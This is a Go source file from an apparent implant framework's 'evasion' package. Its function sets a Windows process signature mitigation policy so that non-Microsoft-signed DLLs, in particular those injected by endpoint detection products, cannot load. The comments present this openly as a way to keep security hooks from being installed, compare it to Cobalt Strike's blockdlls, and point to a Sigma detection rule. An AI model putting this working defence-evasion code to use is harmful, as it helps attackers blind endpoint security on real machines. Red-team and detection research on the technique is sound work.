//go:build windows

package evasion

// BlockNonMSSignedDLLs, for real.
//
// WHAT IT DOES. SetProcessMitigationPolicy(ProcessSignaturePolicy) with
// MicrosoftSignedOnly tells the kernel to refuse any image load into THIS
// process whose signature does not chain to Microsoft. It is the documented,
// supported mechanism — the same one Cobalt Strike's `blockdlls` and
// TangledWinExec's BlockingDLL set on a CHILD process, except applied to
// ourselves.
//
// WHY IT IS WORTH SETTING. Almost every user-mode EDR works by injecting its
// own DLL and hooking from inside the process. That DLL is signed by the
// vendor, not by Microsoft, so this policy makes the kernel refuse it. The
// hooks are then never installed, rather than installed and then patched out —
// which is a meaningfully quieter outcome than unhooking, because there is no
// modified prologue for a memory scan to find afterwards.
//
// THE THREE THINGS THAT MAKE THIS DANGEROUS, all reported rather than hidden:
//
//  1. IT IS IRREVERSIBLE. There is no way to relax the policy for the lifetime
//     of the process. Setting it is a one-way decision.
//  2. IT ALSO BLOCKS OUR OWN LATER LOADS. Anything this framework delivers as a
//     non-Microsoft-signed DLL stops working in this process once the policy is
//     on — the TLS-capture library the `intercept` command fetches through the
//     armory is exactly that shape. A rascal with the policy set and a capture
//     lib to load is a rascal that will fail the second task and look broken.
//  3. THE FAILURE IS A TELL. A legitimate process does not usually refuse its
//     own antivirus. An image-load failure for a vendor DLL in a process that
//     set its own signature policy is a short, very specific detection — see
//     detection/sigma/process_signature_policy_blockdll.yml.
//
// So this returns a result rather than succeeding silently, and the caller
// prints it.

import (
	"fmt"
	"unsafe"

	"golang.org/x/sys/windows"
)

// ProcessSignaturePolicy — the PROCESS_MITIGATION_POLICY enum value.
const processSignaturePolicy = 8

// PROCESS_MITIGATION_BINARY_SIGNATURE_POLICY is a single DWORD of flags:
//
//	bit 0  MicrosoftSignedOnly
//	bit 1  StoreSignedOnly
//	bit 2  MitigationOptIn
//	bit 3  AuditMicrosoftSignedOnly
//	bit 4  AuditStoreSignedOnly
//
// Only bit 0 and bit 3 are used here. AUDIT mode is offered because it is the
// honest way to find out what a host would have blocked before committing to an
// irreversible policy.
const (
	sigPolicyMicrosoftSignedOnly      = 0x1
	sigPolicyAuditMicrosoftSignedOnly = 0x8
)

var (
	modKernel32                 = windows.NewLazySystemDLL("kernel32.dll")
	procSetProcessMitigationPol = modKernel32.NewProc("SetProcessMitigationPolicy")
	procGetProcessMitigationPol = modKernel32.NewProc("GetProcessMitigationPolicy")
)

// blockNonMicrosoftDLLs applies the signature policy to the current process.
//
// audit=true sets AuditMicrosoftSignedOnly instead: nothing is blocked, and the
// kernel logs what WOULD have been. That is the only safe way to learn whether
// this policy breaks the host's own software before turning it on for real.
func blockNonMicrosoftDLLs(audit bool) error {
	if err := procSetProcessMitigationPol.Find(); err != nil {
		return fmt.Errorf("SetProcessMitigationPolicy is unavailable on this Windows "+
			"(it needs 8.1 or newer): %w", err)
	}
	flags := uint32(sigPolicyMicrosoftSignedOnly)
	if audit {
		flags = sigPolicyAuditMicrosoftSignedOnly
	}
	r, _, e := procSetProcessMitigationPol.Call(
		uintptr(processSignaturePolicy),
		uintptr(unsafe.Pointer(&flags)),
		unsafe.Sizeof(flags),
	)
	if r == 0 {
		return fmt.Errorf("SetProcessMitigationPolicy(ProcessSignaturePolicy): %w", e)
	}
	// Read it back. A policy that reports success and does not stick is worse
	// than one that fails, because the operator then believes the process is
	// protected — and the whole value of this knob is the belief that an EDR
	// DLL cannot get in.
	if err := procGetProcessMitigationPol.Find(); err == nil {
		var got uint32
		r2, _, _ := procGetProcessMitigationPol.Call(
			uintptr(windows.CurrentProcess()),
			uintptr(processSignaturePolicy),
			uintptr(unsafe.Pointer(&got)),
			unsafe.Sizeof(got),
		)
		if r2 != 0 && got&flags == 0 {
			return fmt.Errorf("the policy was accepted but reads back as 0x%x — it did not "+
				"stick, so this process is NOT protected", got)
		}
	}
	return nil
}
